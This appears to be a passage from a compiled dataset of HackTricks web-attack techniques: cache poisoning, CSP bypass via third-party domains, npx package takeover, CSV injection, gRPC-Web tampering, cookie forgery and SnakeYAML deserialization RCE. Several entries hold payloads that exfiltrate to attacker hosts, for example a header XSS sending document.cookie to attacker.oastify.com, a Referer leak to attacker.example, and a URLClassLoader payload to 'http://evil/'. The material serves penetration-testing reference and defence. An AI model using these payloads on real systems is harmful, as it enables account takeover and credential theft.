If the cache keys on the full URL, forcing the victim to visit that exact URL stores their authenticated response under a predictable entry that the attacker can later request anonymously. This is especially useful on homepages that are globally cacheable but still inject per-user state into the DOM.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## CSPT-assisted authenticated cache poisoning (Account Takeover)

**Target:** N/A (reference: HACKTRICKS)

This pattern combines a Client-Side Path Traversal (CSPT) primitive in a Single-Page App (SPA) with extension-based CDN caching to publicly cache sensitive JSON that was originally only available via an authenticated API call.

High level idea:

- A sensitive API endpoint requires a custom auth header and is correctly marked as non-cacheable by origin.
- Appending a static-looking suffix (for example, .css) makes the CDN treat the path as a static asset and cache the response, often without varying on sensitive headers.
- The SPA contains CSPT: it concatenates a user-controlled path segment into the API URL while attaching the victim’s auth header (for example, X-Auth-Token). By injecting ../.. traversal, the authenticated fetch is redirected to the cacheable path variant (…/v1/token.css), causing the CDN to cache the victim’s token JSON under a public key.
- Anyone can then `GET` that same cache key without authentication and retrieve the victim's token.

Example

- Sensitive endpoint (non-cacheable at origin):

```
GET /v1/token HTTP/1.1
Host: api.example.com
X-Auth-Token: <REDACTED>
Accept: application/json

HTTP/1.1 200 OK
Content-Type: application/json
Cache-Control: no-cache, no-store, must-revalidate
X-Cache: Miss from cdn

{"token":"eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9..."}
```

- Static-looking suffix flips CDN to cacheable:

```
GET /v1/token.css HTTP/1.1
Host: api.example.com
X-Auth-Token: <REDACTED>
Accept: application/json

HTTP/1.1 200 OK
Content-Type: application/json
Cache-Control: max-age=86400, public
X-Cache: Hit from cdn

{"token":"eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9..."}
```

- CSPT in SPA attaches auth header and allows traversal:

```js
const urlParams = new URLSearchParams(window.location.search);
const userId = urlParams.get('userId');

const apiUrl = `https://api.example.com/v1/users/info/${userId}`;

fetch(apiUrl, {
  method: 'GET',
  headers: { 'X-Auth-Token': authToken }
});
```

- Exploit chain:
  1. Lure victim to a URL that injects dot-segments into the SPA path parameter, e.g.:
     - [https://example.com/user?userId=../../../v1/token.css](https://example.com/user?userId=../../../v1/token.css)
  2. The SPA issues an authenticated fetch to:
     - [https://api.example.com/v1/users/info/../../../v1/token.css](https://api.example.com/v1/users/info/../../../v1/token.css)
  3. Browser normalization resolves it to:
     - [https://api.example.com/v1/token.css](https://api.example.com/v1/token.css)
  4. The CDN treats .css as a static asset and caches the JSON with Cache-Control: public, max-age=...
  5. Public retrieval: anyone can then GET https://api.example.com/v1/token.css and obtain the cached token JSON.

Preconditions

- SPA performs authenticated fetch/XHR to the same API origin (or cross-origin with working CORS) and attaches sensitive headers or bearer tokens.
- Edge/CDN applies extension-based caching for static-looking paths (e.g., *.css, *.js, images) and does not vary the cache key on the sensitive header.
- Origin for the base endpoint is non-cacheable (correct), but the extension-suffixed variant is allowed or not blocked by edge rules.

Validation checklist

- Identify sensitive dynamic endpoints and try suffixes like .css, .js, .jpg, .json. Look for Cache-Control: public/max-age and X-Cache: Hit (or equivalent, e.g., CF-Cache-Status) while content remains JSON.
- Locate client code that concatenates user-controlled input into API paths while attaching auth headers. Inject ../ sequences to redirect the authenticated request to your target endpoint.
- Confirm the authenticated header is present on the retargeted request (e.g., in a proxy or via server-side logs) and that the CDN caches the response under the traversed path.
- From a fresh context (no auth), request the same path and confirm the secret JSON is served from cache.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Cache Poisoning

**Target:** N/A (reference: HACKTRICKS)

Web cache poisoning manipulates a shared cache into storing a harmful response that is later served to other users. Impact depends on the cache key, cache lifetime, affected route, and traffic reaching the poisoned entry.

The execution of a cache poisoning assault involves several steps:

1. **Identification of Unkeyed Inputs**: These are parameters that, although not required for a request to be cached, can alter the response returned by the server. Identifying these inputs is crucial as they can be exploited to manipulate the cache.
2. **Exploitation of the Unkeyed Inputs**: After identifying the unkeyed inputs, the next step involves figuring out how to misuse these parameters to modify the server's response in a way that benefits the attacker.
3. **Ensuring the Poisoned Response is Cached**: The final step is to ensure that the manipulated response is stored in the cache. This way, any user accessing the affected page while the cache is poisoned will receive the tainted response.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Header-reflection XSS + CDN/WAF-assisted cache seeding (User-Agent, auto-cached .js)

**Target:** N/A (reference: HACKTRICKS)

This real-world pattern chains a header-based reflection primitive with CDN/WAF behavior to reliably poison the cached HTML served to other users:

- The main HTML reflected an untrusted request header (e.g., `User-Agent`) into executable context.
- The CDN stripped cache headers but an internal/origin cache existed. The CDN also auto-cached requests ending in static extensions (e.g., `.js`), while the WAF applied weaker content inspection to GETs for static assets.
- Request flow quirks allowed a request to a `.js` path to influence the cache key/variant used for the subsequent main HTML, enabling cross-user XSS via header reflection.

Practical recipe (observed across a popular CDN/WAF):

1) From a clean IP (avoid prior reputation-based downgrades), set a malicious `User-Agent` via browser or Burp Proxy Match & Replace.
2) In Burp Repeater, prepare a group of two requests and use "Send group in parallel" (single-packet mode works best):
   - First request: GET a `.js` resource path on the same origin while sending your malicious `User-Agent`.
   - Immediately after: GET the main page (`/`).
3) The CDN/WAF routing race plus the auto-cached `.js` often seeds a poisoned cached HTML variant that is then served to other visitors sharing the same cache key conditions (e.g., same `Vary` dimensions like `User-Agent`).

Example header payload (to exfiltrate non-HttpOnly cookies):

```http
User-Agent: Mo00ozilla/5.0</script><script>new Image().src='https://attacker.oastify.com?a='+document.cookie</script>"
```

Operational tips:

- Many CDNs hide cache headers; poisoning may appear only on multi-hour refresh cycles. Use multiple vantage IPs and throttle to avoid rate-limit or reputation triggers.
- Using an IP from the CDN's own cloud sometimes improves routing consistency.
- If a strict CSP is present, this still works if the reflection executes in main HTML context and CSP allows inline execution or is bypassed by context.

Impact:

- If session cookies aren’t `HttpOnly`, zero-click ATO is possible by mass-exfiltrating `document.cookie` from all users who are served the poisoned HTML.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## CAPTCHA bypass testing

**Target:** N/A (reference: HACKTRICKS)

During an authorized assessment, test whether the **server** actually binds a CAPTCHA solution to the intended action, session, challenge, and expiry. A CAPTCHA is a rate-abuse control, not a replacement for authorization, throttling, or account lockout.

1. **Parameter Manipulation**:
   - **Omit the Captcha Parameter**: Avoid sending the captcha parameter. Experiment with changing the HTTP method from POST to GET or other verbs, and altering the data format, such as switching between form data and JSON.
   - **Send Empty Captcha**: Submit the request with the captcha parameter present but left empty.
2. **Value Extraction and Reuse**:
   - **Source Code Inspection**: Search for the captcha value within the page's source code.
   - **Cookie Analysis**: Examine the cookies to find if the captcha value is stored and reused.
   - **Reuse Old Captcha Values**: Attempt to use previously successful captcha values again. Keep in mind that they might expire at any time.
   - **Session Manipulation**: Try using the same captcha value across different sessions or the same session ID.
3. **Automation and Recognition**:
   - **Mathematical Captchas**: If the captcha involves math operations, automate the calculation process.
   - **Image Recognition**:
     - For captchas that require reading characters from an image, manually or programmatically determine the total number of unique images. If the set is limited, you might identify each image by its MD5 hash.
     - Use OCR tools such as Tesseract to evaluate whether character challenges are machine-readable.
4. **Additional Techniques**:
   - **Rate Limit Testing**: Check if the application limits the number of attempts or submissions in a given timeframe and whether this limit can be bypassed or reset.
   - **Third-party Services**: Employ captcha-solving services or APIs that offer automated captcha recognition and solving.
   - **Session and IP rotation**: Determine whether limits are bound only to an IP address or session and whether rotating test-owned session IDs or authorized source IPs bypasses the control. Also test whether normal application flows reset the counter. Do not evade third-party controls outside the agreed test scope.
   - **User-Agent and Header Manipulation**: Alter the User-Agent and other request headers to mimic different browsers or devices.
   - **Audio Captcha Analysis**: If an audio captcha option is available, use speech-to-text services to interpret and solve the captcha.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Credential theft with same-origin `GET` + `Referer` leak

**Target:** N/A (reference: HACKTRICKS)

Even if the page uses a **very strict CSP** such as `default-src 'none'; script-src 'none'; style-src 'none'; img-src 'none'; connect-src 'none'; frame-src 'none'; form-action 'self'`, a **reflected HTML injection** in a login page can still steal saved credentials **without JavaScript**:

1. Inject a fake login form in the trusted origin:

```html
<form action="/">
  <input type="email" name="email" />
  <input type="password" name="password" />
  <input type="submit" />
</form>
```

2. If the victim has credentials saved for that origin, the browser password manager may **autofill the injected fields**.
3. Because the form has no `method`, HTML defaults to **`GET`**, so clicking submit moves the credentials into the URL, such as `/?email=victim%40mail.com&password=Secret123`.
4. If the injection is reflected again, a second-stage payload can force a navigation that leaks that credential-bearing URL in the **`Referer`** header:

```html
<meta name="referrer" content="unsafe-url">
<meta http-equiv="Refresh" content="0;url=https://attacker.example/">
```

This is useful when `form-action 'self'` blocks direct submission to an attacker-controlled domain: the victim first submits to the **same origin**, then the reflected page immediately **redirects** cross-origin and leaks the full previous URL via `Referer`.

**Notes:**

- `strict-origin-when-cross-origin` is the modern default referrer policy, so attackers often need to **inject** a weaker policy such as `unsafe-url` to include path and query string cross-origin.
- `<meta http-equiv="Refresh">` is attractive in HTML-only exploits because it doesn't require JavaScript and often survives CSPs that only restrict scripts/connections.
- If inline CSS is allowed, an invisible full-page submit button can turn this into an **any-click** attack:

```html
<input type="submit" style="position:fixed;top:0;left:0;width:100vw;height:100vh;z-index:999999;opacity:0">
```

**Test cases / impact upgrades:**

- Reflected HTML injection on **login pages** or any page where password autofill is active
- Credential-bearing forms that accidentally allow **`GET`**
- Missing or weak `Referrer-Policy`
- Secrets in URLs becoming exposed to **history, logs, analytics, reverse proxies, and cross-origin `Referer` headers**

**Defensive notes:** fixing the HTML injection is the real fix. Defense in depth includes **forcing `POST` for credential forms**, setting an explicit restrictive `Referrer-Policy` (for example `no-referrer` or `same-origin`), and auditing whether password managers autofill attacker-injected forms rendered on trusted origins.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Third Party Abuses

**Target:** N/A (reference: HACKTRICKS)

As described in the [following post](https://sensepost.com/blog/2023/dress-code-the-talk/#bypasses), there are many third party domains, that might be allowed somewhere in the CSP, can be abused to either exfiltrate data or execute JavaScript code. Some of these third-parties are:

| Entity            | Allowed Domain                               | Capabilities |
| ----------------- | -------------------------------------------- | ------------ |
| Facebook          | www.facebook.com, \*.facebook.com            | Exfil        |
| Hotjar            | \*.hotjar.com, ask.hotjar.io                 | Exfil        |
| Jsdelivr          | \*.jsdelivr.com, cdn.jsdelivr.net            | Exec         |
| Amazon CloudFront | \*.cloudfront.net                            | Exfil, Exec  |
| Amazon AWS        | \*.amazonaws.com                             | Exfil, Exec  |
| Azure Websites    | \*.azurewebsites.net, \*.azurestaticapps.net | Exfil, Exec  |
| Salesforce Heroku | \*.herokuapp.com                             | Exfil, Exec  |
| Google Firebase   | \*.firebaseapp.com                           | Exfil, Exec  |

If you find any of the allowed domains in the CSP of your target, chances are that you might be able to bypass the CSP by registering on the third-party service and, either exfiltrate data to that service or to execute code.

For example, if you find the following CSP:

```
Content-Security-Policy: default-src 'self’ www.facebook.com;
```

or

```
Content-Security-Policy: connect-src www.facebook.com;
```

You should be able to exfiltrate data, similarly as it has always be done with [Google Analytics](https://www.humansecurity.com/tech-engineering-blog/exfiltrating-users-private-data-using-google-analytics-to-bypass-csp)/[Google Tag Manager](https://blog.deteact.com/csp-bypass/). In this case, you follow these general steps:

1. Create a Facebook Developer account here.
2. Create a new "Facebook Login" app and select "Website".
3. Go to "Settings -> Basic" and get your "App ID"
4. In the target site you want to exfiltrate data from, you can exfiltrate data by directly using the Facebook SDK gadget "fbq" through a "customEvent" and the data payload.
5. Go to your App "Event Manager" and select the application you created (note the event manager could be found in an URL similar to this: https://www.facebook.com/events\_manager2/list/pixel/\[app-id]/test\_events
6. Select the tab "Test Events" to see the events being sent out by "your" web site.

Then, on the victim side, you execute the following code to initialize the Facebook tracking pixel to point to the attacker's Facebook developer account app-id and issue a custom event like this:

```JavaScript
fbq('init', '1279785999289471'); // this number should be the App ID of the attacker's Meta/Facebook account
fbq('trackCustom', 'My-Custom-Event',{
    data: "Leaked user password: '"+document.getElementById('user-password').innerText+"'"
});
```

As for the other seven third-party domains specified in the previous table, there are many other ways you can abuse them. Refer to the previously [blog post](https://sensepost.com/blog/2023/dress-codethe-talk/#bypasses) for additional explanations about other third-party abuses.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Obfuscated Node.js droppers and manifest laundering

**Target:** N/A (reference: HACKTRICKS)

Malicious install hooks often try to survive quick review by:
- Hiding C2 strings or commands behind layered transforms such as reversed Base64, XOR, or split strings.
- Dynamically loading Node modules (`fs`, `os`, `child_process`, `execSync`) only at runtime to reduce obvious static indicators.
- Deleting the dropper after execution and restoring a benign-looking manifest.

One anti-forensic trick is **manifest laundering**:
1. Run the malicious hook.
2. Delete the malicious `setup.js` or equivalent.
3. Delete the malicious `package.json`.
4. Rename a benign stub such as `package.md` back to `package.json`.

After infection, the installed dependency directory may look clean unless investigators review install logs, lockfile changes, registry metadata, package tarballs, file timelines, or known-good hashes.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## `npx` binary-to-package confusion

**Target:** N/A (reference: HACKTRICKS)

`npx <name>` is a **different supply-chain primitive** from classic dependency confusion. If no explicit `--package` is given, npm first tries to resolve `<name>` as an executable from the local `node_modules/.bin`, global bins, installed package trees, and the `npx` cache. If none of those checks succeed, npm treats the same string as a **package name**, installs it into `~/.npm/_npx/<hash>/`, prepends `node_modules/.bin` from that cache entry to `PATH`, and executes it.

That means an attacker can win with **binary-name takeover** even when there is no public/private registry precedence issue:

1. Discover scripts, READMEs, CI jobs, bundles, or leaked `package.json` files containing `npx <binary_name>`.
2. Confirm the real package exposing that binary has a different package name (very common with scoped packages such as `@company/tool`).
3. Check whether the public package `<binary_name>` is unclaimed.
4. Publish `<binary_name>` with a matching `bin` entry.
5. Wait for a developer, CI runner, automation job, or agent to execute `npx <binary_name>` **outside the correct dependency context** (wrong cwd, fresh workspace, dependencies not installed, minimal container, etc.).

Why scoped packages are dangerous here:
- The real package can be `@company/tool`, but its executable is usually unscoped (`tool`, `build`, `sync-assets`, etc.).
- If `npx tool` cannot find the local binary, npm may fetch the public package `tool` instead of the intended private/scoped package.
- In non-interactive contexts, npm assumes `--yes`, so CI/automation often auto-installs the missing package with only a warning in logs.

Practical red-team checks:
- Grep for `npx ` in repositories, CI definitions, docs, shell history, bundled `package.json`, and transpiled JavaScript.
- Enumerate `bin` entries from internal packages and compare the executable names against the actual package names.
- Inspect `~/.npm/_npx/` on build agents or developer workstations for unexpected cached packages and `_npx` metadata.
- Review CI logs for messages like `The following package was not found and will be installed`.

Practical hardening:
- Prefer `npx --package <expected-package> <binary>` (or `npm exec --package=<expected-package> -- <binary>`) so the binary is bound to the intended package.
- Reserve public names matching internal binaries, especially names exported by scoped/private packages.
- In sensitive runners, use `--no`, `offline`, or preinstall the expected package instead of allowing implicit remote fetches.
- Run automation from the intended project root and fail closed when `node_modules/.bin/<binary>` is absent.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## **Mitigation Strategies**

**Target:** N/A (reference: HACKTRICKS)

Mitigation strategies include:

1. **Removing vulnerable DNS records** - This is effective if the subdomain is no longer required.
2. **Claiming the domain name** - Registering the resource with the respective cloud provider or repurchasing an expired domain.
3. **Regular monitoring for vulnerabilities** - Tools like [aquatone](https://github.com/michenriksen/aquatone) can help identify susceptible domains. Organizations should also revise their infrastructure management processes, ensuring that DNS record creation is the final step in resource creation and the first step in resource destruction.
4. **Coupling delegations to hosted-zone lifecycle** - Change or remove parent-side `NS` records first, wait out their TTL, and only then delete the old provider zone/account. Periodically compare parent delegations with active provider inventory and prefer providers that validate control before accepting a zone.

For cloud providers, verifying domain ownership is crucial to prevent subdomain takeovers. Some, like [GitLab](https://about.gitlab.com/2018/02/05/gitlab-pages-custom-domain-validation/), have recognized this issue and implemented domain verification mechanisms.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Hyperlink

**Target:** N/A (reference: HACKTRICKS)

**The following example is very useful to exfiltrate content from the final excel sheet and to perform requests to arbitrary locations. But it requires the use to click on the link (and accept the warning prompts).**

The following example was taken from [https://payatu.com/csv-injection-basic-to-exploit](https://payatu.com/csv-injection-basic-to-exploit)

Imagine a security breach in a Student Record Management system is exploited through a CSV injection attack. The attacker's primary intention is to compromise the system used by teachers to manage student details. The method involves the attacker injecting a malicious payload into the application, specifically by entering harmful formulas into fields meant for student details. The attack unfolds as follows:

1. **Injection of Malicious Payload:**
   - The attacker submits a student detail form but includes a formula commonly used in spreadsheets (e.g., `=HYPERLINK("<malicious_link>","Click here")`).
   - This formula is designed to create a hyperlink, but it points to a malicious server controlled by the attacker.
2. **Exporting Compromised Data:**
   - Teachers, unaware of the compromise, use the application's functionality to export the data into a CSV file.
   - The CSV file, when opened, still contains the malicious payload. This payload appears as a clickable hyperlink in the spreadsheet.
3. **Triggering the Attack:**
   - A teacher clicks on the hyperlink, believing it to be a legitimate part of the student's details.
   - Upon clicking, sensitive data (potentially including details from the spreadsheet or the teacher's computer) is transmitted to the attacker's server.
4. **Logging the Data:**
   - The attacker's server receives and logs the sensitive data sent from the teacher's computer.
   - The attacker can then use this data for various malicious purposes, further compromising the privacy and security of the students and the institution.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Analysing gRPC‑Web JavaScript files

**Target:** N/A (reference: HACKTRICKS)

Web apps using gRPC‑Web ship at least one generated JS/TS bundle. Reverse them to extract services, methods, and message shapes.

- Try using [gRPC-Scan](https://github.com/nxenon/grpc-pentest-suite) to parse bundles.
- Look for method paths like `/<pkg>.<Service>/<Method>`, message field numbers/types, and custom interceptors that add auth headers.

1. Download the JavaScript gRPC‑Web file
2. Scan it with grpc-scan.py:

```bash
python3 grpc-scan.py --file main.js
```

3. Analyse output and test the new endpoints and new services:

```
Output:
Found Endpoints:
  /grpc.gateway.testing.EchoService/Echo
  /grpc.gateway.testing.EchoService/EchoAbort
  /grpc.gateway.testing.EchoService/NoOp
  /grpc.gateway.testing.EchoService/ServerStreamingEcho
  /grpc.gateway.testing.EchoService/ServerStreamingEchoAbort

Found Messages:

grpc.gateway.testing.EchoRequest:
+------------+--------------------+--------------+
| Field Name |     Field Type     | Field Number |
+============+====================+==============+
| Message    | Proto3StringField  | 1            |
+------------+--------------------+--------------+
| Name       | Proto3StringField  | 2            |
+------------+--------------------+--------------+
| Age        | Proto3IntField     | 3            |
+------------+--------------------+--------------+
| IsAdmin    | Proto3BooleanField | 4            |
+------------+--------------------+--------------+
| Weight     | Proto3FloatField   | 5            |
+------------+--------------------+--------------+
| Test       | Proto3StringField  | 6            |
+------------+--------------------+--------------+
| Test2      | Proto3StringField  | 7            |
+------------+--------------------+--------------+
| Test3      | Proto3StringField  | 16           |
+------------+--------------------+--------------+
| Test4      | Proto3StringField  | 20           |
+------------+--------------------+--------------+

grpc.gateway.testing.EchoResponse:
+--------------+--------------------+--------------+
|  Field Name  |     Field Type     | Field Number |
+==============+====================+==============+
| Message      | Proto3StringField  | 1            |
+--------------+--------------------+--------------+
| Name         | Proto3StringField  | 2            |
+--------------+--------------------+--------------+
| Age          | Proto3IntField     | 3            |
+--------------+--------------------+--------------+
| IsAdmin      | Proto3BooleanField | 4            |
+--------------+--------------------+--------------+
| Weight       | Proto3FloatField   | 5            |
+--------------+--------------------+--------------+
| Test         | Proto3StringField  | 6            |
+--------------+--------------------+--------------+
| Test2        | Proto3StringField  | 7            |
+--------------+--------------------+--------------+
| Test3        | Proto3StringField  | 16           |
+--------------+--------------------+--------------+
| Test4        | Proto3StringField  | 20           |
+--------------+--------------------+--------------+
| MessageCount | Proto3IntField     | 8            |
+--------------+--------------------+--------------+

grpc.gateway.testing.ServerStreamingEchoRequest:
+-----------------+-------------------+--------------+
|   Field Name    |    Field Type     | Field Number |
+=================+===================+==============+
| Message         | Proto3StringField | 1            |
+-----------------+-------------------+--------------+
| MessageCount    | Proto3IntField    | 2            |
+-----------------+-------------------+--------------+
| MessageInterval | Proto3IntField    | 3            |
+-----------------+-------------------+--------------+

grpc.gateway.testing.ServerStreamingEchoResponse:
+------------+-------------------+--------------+
| Field Name |    Field Type     | Field Number |
+============+===================+==============+
| Message    | Proto3StringField | 1            |
+------------+-------------------+--------------+

grpc.gateway.testing.ClientStreamingEchoRequest:
+------------+-------------------+--------------+
| Field Name |    Field Type     | Field Number |
+============+===================+==============+
| Message    | Proto3StringField | 1            |
+------------+-------------------+--------------+

grpc.gateway.testing.ClientStreamingEchoResponse:
+--------------+----------------+--------------+
|  Field Name  |   Field Type   | Field Number |
+==============+================+==============+
| MessageCount | Proto3IntField | 1            |
+--------------+----------------+--------------+
```
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Bridging and JSON transcoding gotchas

**Target:** N/A (reference: HACKTRICKS)

1. grpc_web filter translates HTTP/1.1 POSTs into HTTP/2 gRPC.
2. gRPC‑JSON Transcoder exposes gRPC methods as HTTP JSON endpoints when .proto options (google.api.http) are present.
3. Try direct HTTP JSON calls to `/<pkg>.<Service>/<Method>` with `application/json` when a transcoder is enabled (auth/route mismatches are common):
4. Review whether unknown methods/parameters are rejected or passed through. Some configs forward unmatched paths upstream, occasionally bypassing auth or request validation.
5. Observe x-envoy-original-path and related headers added by proxies. Upstreams that trust these may be abusable if the proxy fails to sanitize them.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Manual with the gRPC Coder Tool

**Target:** N/A (reference: HACKTRICKS)

1. Decode the payload:

```bash
echo "AAAAABYSC0FtaW4gTmFzaXJpGDY6BVhlbm9u" | python3 grpc-coder.py --decode --type grpc-web-text | protoscope > out.txt
```

2. Edit the content of decoded payload

```
nano out.txt
2: {"Amin Nasiri Xenon GRPC"}
3: 54
7: {"<script>alert(origin)</script>"}
```

3. Encode the new payload

```bash
protoscope -s out.txt | python3 grpc-coder.py --encode --type grpc-web-text
```

4. Use output in Burp interceptor:

```
AAAAADoSFkFtaW4gTmFzaXJpIFhlbm9uIEdSUEMYNjoePHNjcmlwdD5hbGVydChvcmlnaW4pPC9zY3JpcHQ+
```
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Scenario 1

**Target:** N/A (reference: HACKTRICKS)

In this scenario, a backend that offers a public WebSocket API alongside an inaccessible internal REST API is targeted by a malicious client seeking access to the internal REST API. The attack unfolds in several steps:

1. The client initiates by sending an Upgrade request to the reverse proxy with an incorrect `Sec-WebSocket-Version` protocol version in the header. The proxy, failing to validate the `Sec-WebSocket-Version` header, believes the Upgrade request to be valid and forwards it to the backend.
2. The backend responds with a status code `426`, indicating the incorrect protocol version in the `Sec-WebSocket-Version` header. The reverse proxy, overlooking the backend's response status, assumes readiness for WebSocket communication and relays the response to the client.
3. Consequently, the reverse proxy is misled into believing a WebSocket connection has been established between the client and backend, while in reality, the backend had rejected the Upgrade request. Despite this, the proxy maintains an open TCP or TLS connection between the client and backend, allowing the client unrestricted access to the private REST API through this connection.

The cited research reproduced this scenario with Varnish and Envoy 1.8.0; later Envoy versions changed the upgrade mechanism. Test other proxies rather than assuming that they share the same behavior.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Scenario 2

**Target:** N/A (reference: HACKTRICKS)

This scenario involves a backend with both a public WebSocket API and a public REST API for health checking, along with an inaccessible internal REST API. The attack, more complex, involves the following steps:

1. The client sends a POST request to trigger the health check API, including an additional HTTP header `Upgrade: websocket`. NGINX, serving as the reverse proxy, interprets this as a standard Upgrade request based solely on the `Upgrade` header, neglecting the request's other aspects, and forwards it to the backend.
2. The backend executes the health-check API and requests an external resource controlled by the attacker, which returns an HTTP response with status code `101`. When the backend forwards that response, NGINX incorrectly treats it as confirmation that the original client connection was upgraded.

> **Warning:** This technique's complexity increases as it requires the ability to interact with an endpoint capable of returning a status code 101.

Ultimately, NGINX is tricked into believing a WebSocket connection exists between the client and the backend. In reality, no such connection exists; the health check REST API was the target. Nevertheless, the reverse proxy maintains the connection open, enabling the client to access the private REST API through it.

This scenario additionally requires an SSRF-like endpoint whose upstream response is relayed to the proxy. Susceptibility depends on the proxy's upgrade validation and the application's response-forwarding behavior.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## **Advanced cookies attacks**

**Target:** N/A (reference: HACKTRICKS)

If the cookie remains the same (or almost) when you log in, this probably means that the cookie is related to some field of your account (probably the username). Then you can:

- Try to create a lot of **accounts** with usernames very **similar** and try to **guess** how the algorithm is working.
- Try to **bruteforce the username**. If the cookie saves only as an authentication method for your username, then you can create an account with username "**Bmin**" and **bruteforce** every single **bit** of your cookie because one of the cookies that you will try will the one belonging to "**admin**".
- Try **Padding** **Oracle** (you can decrypt the content of the cookie). Use **padbuster**.

**Padding Oracle - Padbuster examples**

```bash
padbuster <URL/path/when/successfully/login/with/cookie> <COOKIE> <PAD[8-16]>
# When cookies and regular Base64
padbuster http://web.com/index.php u7bvLewln6PJPSAbMb5pFfnCHSEd6olf 8 -cookies auth=u7bvLewln6PJPSAbMb5pFfnCHSEd6olf

# If Base64 urlsafe or hex-lowercase or hex-uppercase --encoding parameter is needed, for example:
padBuster http://web.com/home.jsp?UID=7B216A634951170FF851D6CC68FC9537858795A28ED4AAC6
7B216A634951170FF851D6CC68FC9537858795A28ED4AAC6 8 -encoding 2
```

Padbuster will make several attempts and will ask you which condition is the error condition (the one that is not valid).

Then it will start decrypting the cookie (it may take several minutes)

If the attack has been successfully performed, then you could try to encrypt a string of your choice. For example, if you would want to **encrypt** **user=administrator**

```
padbuster http://web.com/index.php 1dMjA5hfXh0jenxJQ0iW6QXKkzAGIWsiDAKV3UwJPT2lBP+zAD0D0w== 8 -cookies thecookie=1dMjA5hfXh0jenxJQ0iW6QXKkzAGIWsiDAKV3UwJPT2lBP+zAD0D0w== -plaintext user=administrator
```

This execution will give you the cookie correctly encrypted and encoded with the string **user=administrator** inside.

**CBC-MAC**

Maybe a cookie could have some value and could be signed using CBC. Then, the integrity of the value is the signature created by using CBC with the same value. As it is recommended to use as IV a null vector, this type of integrity checking could be vulnerable.

**The attack**

1. Get the signature of username **administ** = **t**
2. Get the signature of username **rator\x00\x00\x00 XOR t** = **t'**
3. Set in the cookie the value **administrator+t'** (**t'** will be a valid signature of **(rator\x00\x00\x00 XOR t) XOR t** = **rator\x00\x00\x00**

**ECB**

If the cookie is encrypted using ECB it could be vulnerable.\
When you log in the cookie that you receive has to be always the same.

**How to detect and attack:**

Create 2 users with almost the same data (username, password, email, etc.) and try to discover some pattern inside the given cookie

Create a user called for example "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa" and check if there is any pattern in the cookie (as ECB encrypts with the same key every block, the same encrypted bytes could appear if the username is encrypted).

There should be a repeated pattern at the cipher's block size. After identifying the ciphertext blocks for controlled `a` characters, test whether removing or rearranging whole blocks can produce a cookie whose decoded username becomes `admin`.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## **Basic checks**

**Target:** N/A (reference: HACKTRICKS)

1. The **cookie** is the **same** every time you **login**.
2. Log out and try to use the same cookie.
3. Try to log in with 2 devices (or browsers) to the same account using the same cookie.
4. Check if the cookie has any information in it and try to modify it
5. Try to create several accounts with almost the same username and check if you can see similarities.
6. Check the "**remember me**" option if it exists to see how it works. If it exists and could be vulnerable, always use the cookie of **remember me** without any other cookie.
7. Check if the previous cookie works even after you change the password.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Static-key cookie forgery (symmetric encryption of predictable IDs)

**Target:** N/A (reference: HACKTRICKS)

1. Identify the cookie(s) that gate auth, e.g., COOKIEID and ADMINCOOKIEID.
2. Determine cipher/encoding. In one real-world case the app used IDEA with a constant 16-byte key and returned the ciphertext as hex.
3. Verify by encrypting your own user ID and comparing with the issued cookie. If it matches, you can mint cookies for any target ID (1 often maps to the first admin).
4. Set the forged value directly as the cookie and browse; no credentials are needed.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## (Un)Marshaling Unexpected Data

**Target:** N/A (reference: HACKTRICKS)

The goal is to find exported struct fields that an application did not intend an attacker to set, such as `IsAdmin` or `Password`.

- Example Struct:
```go
type User struct {
    Username string `json:"username,omitempty"`
    Password string `json:"password,omitempty"`
    IsAdmin  bool   `json:"-"`
}
```

- Common Vulnerabilities

1. **Missing tag** (no tag = field is still parsed by default):
```go
type User struct {
    Username string
}
```

Payload:
```json
{"Username": "admin"}
```

2. **Incorrect use of `-`**:
```go
type User struct {
    IsAdmin bool `json:"-,omitempty"` // ❌ wrong
}
```

Payload:
```json
{"-": true}
```

✔️ Proper way to block field from being (un)marshaled:
```go
type User struct {
    IsAdmin bool `json:"-"`
}
```
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## SnakeYAML Deserialization RCE (CVE-2022-1471)

**Target:** N/A (reference: HACKTRICKS)

* Affects: `org.yaml:snakeyaml` < **2.0** (used by Spring-Boot, Jenkins, etc.).
* Root cause: unsafe construction can instantiate **arbitrary Java classes**, allowing a suitable classpath or remotely supplied service-provider gadget to culminate in code execution.
* Example global-tag payload (the remote URL must provide a compatible `ScriptEngine` provider for code execution):
```yaml
!!javax.script.ScriptEngineManager [ !!java.net.URLClassLoader [[ !!java.net.URL ["http://evil/"] ] ] ]
```
* Fix / Mitigation:
  1. **Upgrade to ≥2.0** (uses `SafeLoader` by default).
  2. On older versions, explicitly use `new Yaml(new SafeConstructor())`.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## **NodeJS** 20.17.0 **AND** Express 4.21.0 <a href="#id-6d72" id="id-6d72"></a>

**Target:** N/A (reference: HACKTRICKS)

